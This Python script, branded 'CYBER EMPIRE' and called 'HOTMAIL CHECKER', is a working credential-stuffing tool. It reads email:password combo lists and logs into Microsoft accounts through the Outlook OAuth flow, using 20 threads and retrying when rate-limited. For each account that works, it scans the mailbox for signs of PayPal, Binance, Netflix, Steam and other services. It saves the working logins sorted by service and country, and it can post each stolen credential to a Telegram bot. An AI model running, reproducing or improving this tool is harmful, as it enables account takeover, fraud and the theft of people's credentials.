import os
import uuid
import html
import concurrent.futures
from colorama import *
import time

try:
    import requests
except ImportError:
    os.system('pip install requests')
    import requests

init(autoreset=True)

PRICING_HEADER = """==========

# BY CYBER EMPIRE

https://t.me/+yp-mRDLcRUI0Yzhh
==========
"""

a, b = 0, 0
SEND_TO_TG = False
Tok = ""
id = ""
KEYWORD = ""

use_tg = input('Do you want to send results to Telegram? (y/n): ').strip().lower()
if use_tg == 'y':
    Tok = input('USE BOT TOKEN: ').strip()
    id = input('USE TELEGRAM ID: ').strip()
    SEND_TO_TG = True
os.system('cls' if os.name == 'nt' else 'clear')
KEYWORD = input('Enter keyword to search for: ').strip().lower()

def notify_telegram(text):
    if not SEND_TO_TG:
        return
    try:
        requests.post(
            f"https://api.telegram.org/bot{Tok}/sendMessage",
            data={"chat_id": id, "text": text, "parse_mode": "HTML"}
        )
    except Exception as e:
        print(f"[Telegram Error] {e}")

def write_with_header(filename, content):
    if not os.path.exists(filename):
        with open(filename, "w", encoding="utf-8") as f:
            f.write(PRICING_HEADER)
    with open(filename, "a", encoding="utf-8") as f:
        f.write(content + "\n")

class All:
    @staticmethod
    def get_info(email, password, token, cid):
        global a, b
        headers_profile = {
            "User-Agent": "Outlook-Android/2.0",
            "Authorization": f"Bearer {token}",
            "X-AnchorMailbox": f"CID:{cid}",
            "Accept": "application/json"
        }

        profile = requests.get("https://substrate.office.com/profileb2/v2.0/me/V1Profile", headers=headers_profile).json()

        name = profile.get('names', [{}])[0].get('displayName', 'Unknown')
        location = profile.get('accounts', [{}])[0].get('location', 'Unknown').replace(" ", "_")

        services_url = f"https://outlook.live.com/owa/{email}/startupdata.ashx?app=Mini&n=0"
        headers_services = {
            "authorization": f"Bearer {token}",
            "x-owa-sessionid": cid,
            "x-owa-correlationid": cid,
            "user-agent": "Mozilla/5.0",
            "referer": "https://outlook.live.com/",
            "content-type": "application/json"
        }

        response = requests.post(services_url, headers=headers_services, data="").text.lower()
        
        keyword_count = response.count(KEYWORD.lower())
        keyword_info = f" | KEYWORD: {KEYWORD} | COUNT: {keyword_count}" if keyword_count > 0 else " | KEYWORD NOT FOUND"

        services = {
            '✅ Facebook': 'security@facebookmail.com',
            '✅ Instagram': 'security@mail.instagram.com',
            '✅ PUBG': "noreply@pubgmobile.com",
            '✅ Konami': 'nintendo-noreply@ccg.nintendo.com',
            '✅ TikTok': 'register@account.tiktok.com',
            '✅ Twitter': 'info@x.com',
            '✅ PayPal': 'service@paypal.com.br',
            '✅ Shein Pedidos': 'Shein confirmação de pedido',
            '✅ Binance': 'do-not-reply@ses.binance.com',
            '✅ AmazonPay': 'PAYMENTS-UPDATE@AMAZON.COM.BR',
            '✅ MagazineAcc': 'noreply@magazineluiza.com.br',
            '✅ Netflix': 'info@account.netflix.com',
            '✅ PlayStation': 'reply@txn-email.playstation.com',
            '✅ Supercell': 'noreply@id.supercell.com',
            '✅ EpicGames': 'help@acct.epicgames.com',
            '✅ Spotify': 'no-reply@spotify.com',
            '✅ Rockstar': 'noreply@rockstargames.com',
            '✅ Xbox': 'xboxreps@engage.xbox.com',
            '✅ Microsoft': 'account-security-noreply@accountprotection.microsoft.com',
            '✅ Steam': 'noreply@steampowered.com',
            '✅ Roblox': 'accounts@roblox.com',
            '✅ EA Sports': 'EA@e.ea.com',
            '✅ Latam': 'news@latampassmail.com',
            '✅ Bitkub': 'no-reply@bitkub.com',
            '✅ Latam': 'info@latampassmail.com',
            '✅ Latam': 'ilatam@mails.latam.com',
            '✅ Discord': 'noreply@discord.com'
        }

        hits = [service for service, marker in services.items() if marker in response]
        hits_text = ", ".join(hits) if hits else "No services detected"

        a += 1
        result_line_country = f"{email}:{password} | Country: {location}"
        result_line_no_cap = f"{email}:{password}"
        result_line = f"{email}:{password} | Name: {name} | Country: {location}{keyword_info}"
        print(f"{Fore.GREEN}[+] {email}:{password} | Name: {name} | Country: {location}{keyword_info} | Services: {hits_text}{Style.RESET_ALL}")

        write_with_header("Hotmail_valids.txt", result_line_no_cap)
        write_with_header("Hotmail_valid_with_cap.txt", result_line)
        write_with_header(f"Hotmail_valid_{location}.txt", result_line_country)

        for hit in hits:
            filename = hit.replace("✅ ", "") + ".txt"
            write_with_header(filename, result_line_no_cap)
            
        if keyword_count > 0:
            write_with_header(f"{KEYWORD}.txt", result_line_no_cap)

        message = (
            "✨ <b>New Credential Found!</b> ✨\n"
            "━━━━━━━━━━━━━━━━━━\n"
            f"📧 <b>Email:</b> <code>{html.escape(email)}</code>\n"
            f"🔐 <b>Password:</b> <code>{html.escape(password)}</code>\n"
            f"👤 <b>Name:</b> {html.escape(name)}\n"
            f"🌍 <b>Country:</b> {html.escape(location)}\n"
            f"📝 <b>Keyword:</b> <code>{html.escape(KEYWORD if KEYWORD else 'N/A')}</code> ({keyword_count} occurrences)\n"
            f"📦 <b>Services:</b> {html.escape(hits_text)}\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "👨‍💻 <b>Coder:</b> @CyberEmpireSuporte\n"
            "🚀 <b>Join Us:</b> t.me/+yp-mRDLcRUI0Yzhh"
        )
        notify_telegram(message)

    @staticmethod
    def get_token(email, password, cookies, headers):
        try:
            code = headers.get('Location').split('code=')[1].split('&')[0]
            cid = cookies.get('MSPCID', '').upper()
            url = "https://login.microsoftonline.com/consumers/oauth2/v2.0/token"
            data = {
                "client_info": "1",
                "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
                "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D",
                "grant_type": "authorization_code",
                "code": code,
                "scope": "profile openid offline_access https://outlook.office.com/M365.Access"
            }
            res = requests.post(url, data=data, headers={"Content-Type": "application/x-www-form-urlencoded"})
            token = res.json().get("access_token")
            if token:
                All.get_info(email, password, token, cid)
        except Exception as e:
            print(f"[Token Error] {e}")

    @staticmethod
    def login(email, password, url, ppft, referer, cookies, retry_count=0):
        try:
            data = f"i13=1&login={email}&loginfmt={email}&type=11&passwd={password}&PPFT={ppft}&NewUser=1"
            headers = {
                "Content-Type": "application/x-www-form-urlencoded",
                "User-Agent": "Mozilla/5.0",
                "Referer": f"{referer}haschrome=1",
                "Cookie": "; ".join([f"{k}={v}" for k, v in cookies.items()])
            }
            res = requests.post(url, data=data, headers=headers, allow_redirects=False)
            set_cookies = res.cookies.get_dict()
            location_headers = res.headers
            
            if 'Too Many Requests' in res.text:
                if retry_count < 2:
                    time.sleep(1)
                    return All.login(email, password, url, ppft, referer, cookies, retry_count + 1)
                else:
                    return
            
            if any(k in set_cookies for k in ["JSH", "WLSSC", "ANON"]):
                All.get_token(email, password, set_cookies, location_headers)
            elif 'This helps protect your account when you' in res.text:
                print(f"{Fore.YELLOW}[2FA] {email}:{password}{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}[~] {email}:{password}{Style.RESET_ALL}")
        except Exception as e:
            print(f"[ERROR] {e}")

    @staticmethod
    def get_auth(email, password):
        try:
            headers = {"User-Agent": "Mozilla/5.0"}
            url = (
                f"https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?"
                f"client_info=1&haschrome=1&login_hint={email}&mkt=en&response_type=code&"
                f"client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59&"
                f"scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access&"
                f"redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D"
            )
            response = requests.get(url, headers=headers)
            cookies = response.cookies.get_dict()
            post_url = response.text.split("urlPost:'")[1].split("'")[0]
            ppft = response.text.split('name="PPFT" id="i0327" value="')[1].split('"')[0]
            referer = response.url.split('haschrome=1')[0]
            All.login(email, password, post_url, ppft, referer, cookies)
        except Exception as e:
            print(f"")

    @staticmethod
    def run():
        file = input('Enter combo file path (.txt): ').strip()
        if not file:
            print("Error: File path cannot be empty.")
            return
        if not os.path.exists(file):
            print(f"Error: File '{file}' does not exist.")
            return
        with open(file, 'r', encoding='utf-8') as f:
            with concurrent.futures.ThreadPoolExecutor(max_workers=20) as executor:
                for line in f:
                    try:
                        if ':' in line:
                            email, password = line.strip().split(':', 1)
                            executor.submit(All.get_auth, email, password)
                    except Exception as e:
                        print(f"[Combo Parse Error] {e}")

if __name__ == '__main__':
    os.system('cls' if os.name == 'nt' else 'clear')
    print(f"{Fore.CYAN}HOTMAIL CHECKER{Style.RESET_ALL}")
    print(f"{Fore.LIGHTGREEN_EX}Results will be saved in results.txt{Style.RESET_ALL}\n")
    print(f"{Fore.YELLOW}Keyword set: {KEYWORD}{Style.RESET_ALL}\n")
    All.run()
